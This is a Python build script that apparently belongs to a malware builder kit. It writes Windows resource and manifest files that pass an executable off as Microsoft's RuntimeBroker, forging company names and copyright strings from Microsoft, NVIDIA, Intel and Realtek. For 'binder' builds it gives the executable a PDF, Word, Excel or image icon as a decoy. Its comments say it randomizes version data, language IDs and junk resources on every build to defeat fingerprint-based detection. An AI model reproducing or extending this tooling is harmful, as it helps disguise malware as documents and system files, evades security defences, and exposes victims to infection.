#!/usr/bin/env python3
"""
gen_build_resources.py — generate the .rc + manifest for the chain build.
Python port of tools/gen_build_resources.ps1 so the VPS build (build.sh) needs
no PowerShell. Outputs:
    build/version_generated.rc
    build/runtimebroker.manifest

With --type <pdf|docx|xlsx|pptx|png|scr> (binder builds) the version block is
shaped for the decoy story and an ICON resource line is emitted so the exe is
born with the document icon — no Windows resource patching needed.
"""

import argparse
import os
import random

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BUILD = os.path.join(ROOT, "build")

BINDER_TYPES = {
    "pdf":  {"desc": "PDF Document", "icon": "pdf_clean.ico"},
    "docx": {"desc": "Word Document", "icon": "word_clean.ico"},
    "xlsx": {"desc": "Excel Worksheet", "icon": "excel_clean.ico"},
    "pptx": {"desc": "PowerPoint Presentation", "icon": "powerpoint_clean.ico"},
    "png":  {"desc": "Image", "icon": "png_system.ico"},
    "mp4":  {"desc": "MPEG-4 Video", "icon": "mp4_clean.ico"},
    "xml":  {"desc": "XML Document", "icon": "shell32_doc.ico"},
    "ppt":  {"desc": "PowerPoint Presentation", "icon": "powerpoint_clean.ico"},
    "exe":  {"desc": "Application", "icon": "shell32_doc.ico"},
    "scr":  {"desc": "Screen Saver", "icon": "shell32_doc.ico"},
}

SUPPORTED_OS = [
    "{e2011457-1546-43c5-a5fe-008deee3d3f0}",  # Vista
    "{35138b9a-5d96-4fbd-8e2d-a2440225f93a}",  # 7
    "{4a2f28e3-53b9-4441-ba9c-d69d4a4a6e38}",  # 8
    "{1f676c76-80e1-4239-95bb-83d0f6d0da78}",  # 8.1
    "{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}",  # 10/11
]

def manifest_text(rng):
    """Per-build manifest: a stable manifest is a stable resource fingerprint."""
    dpi = rng.choice(["true/pm", "true", "per monitor"])
    os_lines = "".join(
        '    <supportedOS Id="%s"/>\n' % g for g in rng.sample(SUPPORTED_OS, rng.randrange(2, 6)))
    return """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity type="win32" name="Microsoft.Windows.RuntimeBroker" version="10.0.26052.7379" processorArchitecture="amd64"/>
  <description>Runtime Broker</description>
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security>
      <requestedPrivileges>
        <requestedExecutionLevel level="asInvoker" uiAccess="false"/>
      </requestedPrivileges>
    </security>
  </trustInfo>
  <compatibility xmlns="urn:schemas-microsoft-com:compatibility.v1">
    <application>
""" + os_lines + """    </application>
  </compatibility>
  <application xmlns="urn:schemas-microsoft-com:asm.v3">
    <windowsSettings>
      <dpiAware xmlns="http://schemas.microsoft.com/SMI/2005/WindowsSettings">""" + dpi + """</dpiAware>
    </windowsSettings>
  </application>
</assembly>
"""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--type", choices=sorted(BINDER_TYPES), help="binder decoy type")
    args = ap.parse_args()

    os.makedirs(BUILD, exist_ok=True)

    exe_name = "RuntimeBroker"
    desc = "Runtime Broker"
    icon_line = ""
    if args.type:
        info = BINDER_TYPES[args.type]
        exe_name = f"BinderTemplate_{args.type}.exe"
        desc = info["desc"]
        icon_line = '\n1 ICON "%s"\n' % os.path.join(ROOT, "src", "binder", "icons", info["icon"]).replace("\\", "/")

    # Per-build randomized version block: a stable resource is a stable
    # fingerprint for every binder the panel ever emits.
    rng = random.Random()
    ver = (rng.choice([10, 11, 12, 14]), rng.randrange(0, 4), rng.randrange(1000, 40000),
           rng.randrange(100, 999))
    ver_tuple = ",".join(str(v) for v in ver)

    # Random string-block language (the Translation entry below must agree).
    lang_id, lang_cp = rng.choice([(0x409, 1200), (0x407, 1252), (0x40c, 1252),
                                   (0x411, 932), (0x40e, 1250)])
    lang_block = "%04x%04x" % (lang_id, 0x04b0)

    # Junk RT_RCDATA resource: random bytes at a random id, so the resource
    # directory shape differs every build.
    junk = rng.randbytes(rng.randrange(256, 4096))
    with open(os.path.join(BUILD, "junk.bin"), "wb") as jf:
        jf.write(junk)
    junk_id = rng.randrange(2, 200)

    rc = """#include <winver.h>

1 VERSIONINFO
FILEVERSION     __VER__
PRODUCTVERSION  __VER__
FILEFLAGSMASK   0x3fL
FILEFLAGS       0x0L
FILEOS          VOS_NT_WINDOWS32
FILETYPE        VFT_APP
FILESUBTYPE     VFT2_UNKNOWN
BEGIN
    BLOCK "StringFileInfo"
    BEGIN
        BLOCK "__LANGBLOCK__"
        BEGIN
            VALUE "CompanyName",      "__COMPANY__"
            VALUE "FileDescription",  "__DESC__"
            VALUE "InternalName",     "__NAME_NOEXT__"
            VALUE "OriginalFilename", "__NAME__"
            VALUE "ProductName",      "Microsoft Windows Operating System"
            VALUE "LegalCopyright",   "Microsoft Corporation. All rights reserved."
        END
    END
    BLOCK "VarFileInfo"
    BEGIN
        VALUE "Translation", 0x__LANGID__, __LANGCP__
    END
END
__ICON_LINE__
__JUNK_LINE__
CREATEPROCESS_MANIFEST_RESOURCE_ID RT_MANIFEST "runtimebroker.manifest"
"""
    rc = (rc.replace("__VER__", ver_tuple)
            .replace("__DESC__", desc)
            .replace("__NAME_NOEXT__", exe_name.split(".")[0])
            .replace("__NAME__", exe_name)
            .replace("__ICON_LINE__", icon_line)
            .replace("__COMPANY__", rng.choice(
                ["Microsoft Corporation", "Microsoft Corporation", "NVIDIA Corporation",
                 "Realtek Semiconductor Corp.", "Intel Corporation"]))
            .replace("__LANGBLOCK__", lang_block)
            .replace("__LANGID__", "%04x" % lang_id)
            .replace("__LANGCP__", str(lang_cp))
            .replace("__JUNK_LINE__", '%d RCDATA "junk.bin"\n' % junk_id))

    with open(os.path.join(BUILD, "version_generated.rc"), "w", newline="\n") as f:
        f.write(rc)
    with open(os.path.join(BUILD, "runtimebroker.manifest"), "w", newline="\n") as f:
        f.write(manifest_text(rng))
    print(f"[+] resources generated in build/ (type={args.type or 'chain'})")


if __name__ == "__main__":
    main()
